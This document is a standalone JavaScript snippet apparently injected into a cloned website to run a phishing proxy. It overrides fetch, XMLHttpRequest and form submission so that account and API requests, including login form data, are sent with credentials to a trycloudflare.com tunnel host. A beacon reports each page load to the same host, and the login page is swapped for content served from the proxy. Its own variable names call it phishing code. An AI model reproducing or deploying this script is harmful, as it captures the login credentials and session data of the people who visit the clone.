(function () {
  var R = 'https://yeah-sword-cameras-acceptable' + '.trycloudflare.com';
  var PATHS = ['/api/', '/account/'];
  function isRel(u) { return PATHS.some(function (p) { return u.indexOf(p) === 0; }); }
  function rw(u) {
    try {
      var x = new URL(u, location.href);
      if (x.origin === location.origin && isRel(x.pathname)) return R + x.pathname + x.search;
    } catch (e) { /* keep */ }
    return u;
  }
  var of = window.fetch;
  window.fetch = function (i, init) {
    if (typeof i === 'string') i = rw(i);
    else if (i instanceof Request) i = new Request(rw(i.url), i);
    if (init && typeof init === 'object') init = Object.assign({}, init, { credentials: 'include' });
    return of.call(window, i, init);
  };
  // v3: click-detection beacon — every page load of the clone pings the proxy
  try {
    var _bd = JSON.stringify({ ev: 'load', p: location.pathname, r: document.referrer || '', w: screen.width + 'x' + screen.height });
    if (navigator.sendBeacon) {
      navigator.sendBeacon(R + '/_cap/beat', new Blob([_bd], { type: 'text/plain' }));
    } else {
      of.call(window, R + '/_cap/beat', { method: 'POST', mode: 'no-cors', credentials: 'include', body: _bd })['catch'](function () {});
    }
  } catch (e) { /* beacon is best-effort */ }
  var oo = XMLHttpRequest.prototype.open;
  XMLHttpRequest.prototype.open = function () {
    var a = Array.prototype.slice.call(arguments);
    if (typeof a[1] === 'string') a[1] = rw(a[1]);
    return oo.apply(this, a);
  };
  if (!window.__phishFormHooked) {
    window.__phishFormHooked = true;
    window.addEventListener('submit', function (ev) {
      var f = ev.target;
      var action = f.getAttribute('action') || location.href;
      var x;
      try { x = new URL(action, location.href); } catch (e) { return; }
      if (x.origin !== location.origin || !isRel(x.pathname)) return;
      ev.preventDefault();
      var url = R + x.pathname + x.search;
      var data = new FormData(f);
      var enc = (f.getAttribute('enctype') || '').indexOf('multipart') === -1;
      var body = enc ? new URLSearchParams(data).toString() : data;
      of.call(window, url, {
        method: (f.getAttribute('method') || 'get').toUpperCase(),
        body: body,
        credentials: 'include',
        redirect: 'manual',
        headers: enc ? { 'Content-Type': 'application/x-www-form-urlencoded' } : {},
      }).then(function (res) {
        if (res.type === 'opaqueredirect' || res.status === 0 || (res.status >= 300 && res.status < 400)) {
          location.href = '/admin';
          return;
        }
        return res.text().then(function (html) {
          document.open();
          document.write(html);
          document.close();
        });
      }).catch(function () { location.reload(); });
    }, true);
  }
  if (!window.__phishLoaded && /\/account\/login/.test(location.pathname)) {
    window.__phishLoaded = true;
    of.call(window, R + '/account/login', { credentials: 'include' }).then(function (res) {
      return res.text();
    }).then(function (html) {
      document.open();
      document.write(html);
      document.close();
    }).catch(function () { /* keep static mirror */ });
  }
})();
